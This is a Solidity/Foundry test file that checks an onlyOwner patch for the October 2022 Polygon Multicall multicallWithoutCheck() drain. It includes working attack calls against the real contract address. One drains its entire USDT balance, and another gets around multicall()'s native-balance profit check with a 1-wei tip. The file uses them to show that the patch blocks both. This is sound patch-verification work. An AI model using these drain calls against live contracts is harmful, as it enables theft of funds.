// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Multicall multicallWithoutCheck() drain (Polygon, Oct 2022).
//
// The fix (patch/fix.diff): multicallWithoutCheck() and multicall() get the contract's
// existing onlyOwner modifier. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/contracts/Multicall.sol) compiled with the on-chain contract's
// exact compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-MulticallWithoutCheck_exp --match-path test/MulticallWithoutCheck_patch.sol -vv

struct Call {
    address target;
    bytes callData;
    uint256 value;
}

interface IMulticall {
    function multicall(Call[] memory calls) external payable;
    function multicallWithoutCheck(Call[] memory calls) external payable;
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

/// Sends 1 wei of MATIC back to its caller, so multicall()'s native-balance "No profits"
/// check passes inside a batch that also moves the contract's USDT.
contract Tipper {
    function tip() external {
        (bool ok,) = msg.sender.call{value: 1}("");
        require(ok, "tip failed");
    }
}

contract MulticallWithoutCheckPatchTest is Test {
    IMulticall constant TARGET = IMulticall(0x940cE652A51EBadB5dF09d605dBEDA95fDcF697b);
    IERC20Min constant USDT = IERC20Min(0xc2132D05D31c914a87C6611C10748AEb04B58e8F);
    string constant PATCHED_RUNTIME = "patch/runtime/0x940ce652a51ebadb5df09d605dbeda95fdcf697b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 34_743_770);
        vm.label(address(TARGET), "Multicall");
        vm.label(address(USDT), "USDT");
    }

    function _applyPatch() internal {
        vm.etch(address(TARGET), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// `owner` is the only state variable (slot 0, set to the deployer in the constructor).
    /// The offline fork snapshot only holds the slots the original PoC touched, so slot 0
    /// reads 0 here; the test writes a stand-in owner into it (same slot, nothing else).
    function _setOwner(address owner) internal {
        vm.store(address(TARGET), bytes32(0), bytes32(uint256(uint160(owner))));
    }

    /// The DeFiHackLabs attack from test/MulticallWithoutCheck_exp.sol: one Call that makes
    /// Multicall transfer its whole USDT balance to `to`.
    function _drainCalls(address to) internal view returns (Call[] memory calls) {
        uint256 bal = USDT.balanceOf(address(TARGET));
        calls = new Call[](1);
        calls[0] = Call({
            target: address(USDT),
            callData: abi.encodeWithSignature("transfer(address,uint256)", to, bal),
            value: 0
        });
    }

    /// Control: on the original code anyone drains Multicall's USDT.
    function test_vulnerable_anyoneDrainsUsdt() public {
        uint256 before = USDT.balanceOf(address(TARGET));
        assertEq(USDT.balanceOf(address(this)), 0);
        TARGET.multicallWithoutCheck(_drainCalls(address(this)));
        emit log_named_decimal_uint("vulnerable: attacker USDT", USDT.balanceOf(address(this)), 6);
        emit log_named_decimal_uint("vulnerable: Multicall USDT", USDT.balanceOf(address(TARGET)), 6);
        assertEq(before, 619_748_460, "fork-block balance");
        assertEq(USDT.balanceOf(address(this)), before, "attacker got the whole balance");
        assertEq(USDT.balanceOf(address(TARGET)), 0, "Multicall drained");
    }

    /// The patched contract: the same call reverts and no USDT moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 before = USDT.balanceOf(address(TARGET));
        Call[] memory calls = _drainCalls(address(this));
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        TARGET.multicallWithoutCheck(calls);
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(this)), 6);
        emit log_named_decimal_uint("patched: Multicall USDT", USDT.balanceOf(address(TARGET)), 6);
        assertEq(USDT.balanceOf(address(this)), 0, "attacker got nothing");
        assertEq(USDT.balanceOf(address(TARGET)), before, "Multicall keeps its USDT");
    }

    /// The USDT drain plus a Call that tips Multicall 1 wei of MATIC: passes multicall()'s
    /// "No profits" check, which only watches the native balance.
    function _drainViaCheckedTwin() internal returns (Call[] memory calls) {
        Tipper tipper = new Tipper();
        vm.deal(address(tipper), 1);
        Call[] memory drain = _drainCalls(address(this));
        calls = new Call[](2);
        calls[0] = drain[0];
        calls[1] = Call({target: address(tipper), callData: abi.encodeWithSelector(Tipper.tip.selector), value: 0});
    }

    /// Control: on the original code the "checked" multicall() drains the USDT just as well.
    function test_vulnerable_checkedMulticallAlsoDrains() public {
        uint256 before = USDT.balanceOf(address(TARGET));
        TARGET.multicall(_drainViaCheckedTwin());
        emit log_named_decimal_uint("vulnerable multicall(): attacker USDT", USDT.balanceOf(address(this)), 6);
        assertEq(USDT.balanceOf(address(this)), before, "attacker got the whole balance");
    }

    /// The checked twin is gated too, so the same batch now reverts.
    function test_patched_multicallAlsoOwnerOnly() public {
        _applyPatch();
        uint256 before = USDT.balanceOf(address(TARGET));
        Call[] memory calls = _drainViaCheckedTwin();
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        TARGET.multicall(calls);
        assertEq(USDT.balanceOf(address(this)), 0, "attacker got nothing");
        assertEq(USDT.balanceOf(address(TARGET)), before, "Multicall keeps its USDT");
    }

    /// The owner can still batch arbitrary calls: here it moves the USDT to itself.
    function test_patched_ownerCanStillBatch() public {
        _applyPatch();
        address owner = makeAddr("owner");
        _setOwner(owner);
        uint256 before = USDT.balanceOf(address(TARGET));
        uint256 ownerBefore = USDT.balanceOf(owner);
        Call[] memory calls = _drainCalls(owner); // build first: its balanceOf call would consume the prank
        vm.prank(owner);
        TARGET.multicallWithoutCheck(calls);
        emit log_named_address("patched: owner", owner);
        emit log_named_decimal_uint("patched: owner received USDT", USDT.balanceOf(owner) - ownerBefore, 6);
        assertEq(USDT.balanceOf(owner), ownerBefore + before, "owner's batch executed");
        assertEq(USDT.balanceOf(address(TARGET)), 0);
    }
}
